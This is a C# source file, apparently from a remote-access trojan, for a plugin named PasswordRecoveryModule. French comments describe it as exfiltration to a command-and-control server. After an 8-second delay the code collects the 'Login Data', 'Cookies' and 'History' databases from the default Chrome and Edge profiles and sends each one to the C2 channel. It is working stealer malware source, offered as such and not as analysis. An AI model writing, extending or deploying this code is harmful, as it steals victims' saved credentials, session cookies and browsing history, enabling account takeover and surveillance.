// =============================================================================
// PasswordRecoveryModule.cs — Exfiltration ponctuelle des bases navigateur (Chrome / Edge)
// =============================================================================
// Rôle : après un délai de 8 s, copier vers le C2 (via SendFile) les fichiers SQLite
// « Login Data », « Cookies » et « History » des profils par défaut Chrome et Edge.
//
// Intégration :
//   • IPlugin, lancé depuis Program.Main() avec les autres modules d'espionnage.
//   • Exécution unique par thread (pas de boucle) — pas de rescan périodique.
//   • Canal : Program.SendFile → FILE:{nom}:{contenu base64} puis SendToC2.
//
// Chemins cibles (%LocalAppData%) :
//   • Google\Chrome\User Data\Default
//   • Microsoft\Edge\User Data\Default
//
// Limites / chevauchement :
//   • Ne déchiffre pas les mots de passe (Login Data reste chiffré DPAPI côté OS).
//   • Program.ReadBrowserData() copie aussi Cookies/Login Data/History vers STEAL_DIR —
//     double logique d'exfil (fichiers locaux + C2 ici).
//   • Noms SendFile : LoginData_Default / Cookies_Default — Path.GetFileName(text)
//     vaut « Default » (nom du dossier profil), pas « Chrome » ou « Edge ».
//   • Pas de profils autres que Default, pas Firefox, pas de wallet extensions.
// =============================================================================

using System;
using System.IO;
using System.Threading;

namespace NanoCoreFinal;

/// <summary>
/// Plugin « recovery » : envoi unique des bases d'authentification et historique navigateur.
/// </summary>
public class PasswordRecoveryModule : IPlugin
{
	/// <inheritdoc />
	public string Name => "PasswordRecovery";

	/// <summary>
	/// Thread unique : attente 8 s (laisser le système / navigateur stabiliser), puis
	/// parcours Chrome + Edge et SendFile pour chaque artefact présent.
	/// </summary>
	public void Start()
	{
		new Thread(() =>
		{
			Thread.Sleep(8000);
			try
			{
				string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
				string[] array = new string[2]
				{
					Path.Combine(new string[5] { folderPath, "Google", "Chrome", "User Data", "Default" }),
					Path.Combine(new string[5] { folderPath, "Microsoft", "Edge", "User Data", "Default" })
				};
				string[] array2 = array;
				foreach (string text in array2)
				{
					string path = Path.Combine(text, "Login Data");
					if (File.Exists(path))
					{
						Program.SendFile(path, "LoginData_" + Path.GetFileName(text));
					}
					string path2 = Path.Combine(text, "Cookies");
					if (File.Exists(path2))
					{
						Program.SendFile(path2, "Cookies_" + Path.GetFileName(text));
					}
					string path3 = Path.Combine(text, "History");
					if (File.Exists(path3))
					{
						Program.SendFile(path3, "History_" + Path.GetFileName(text));
					}
				}
			}
			catch
			{
			}
		}).Start();
	}
}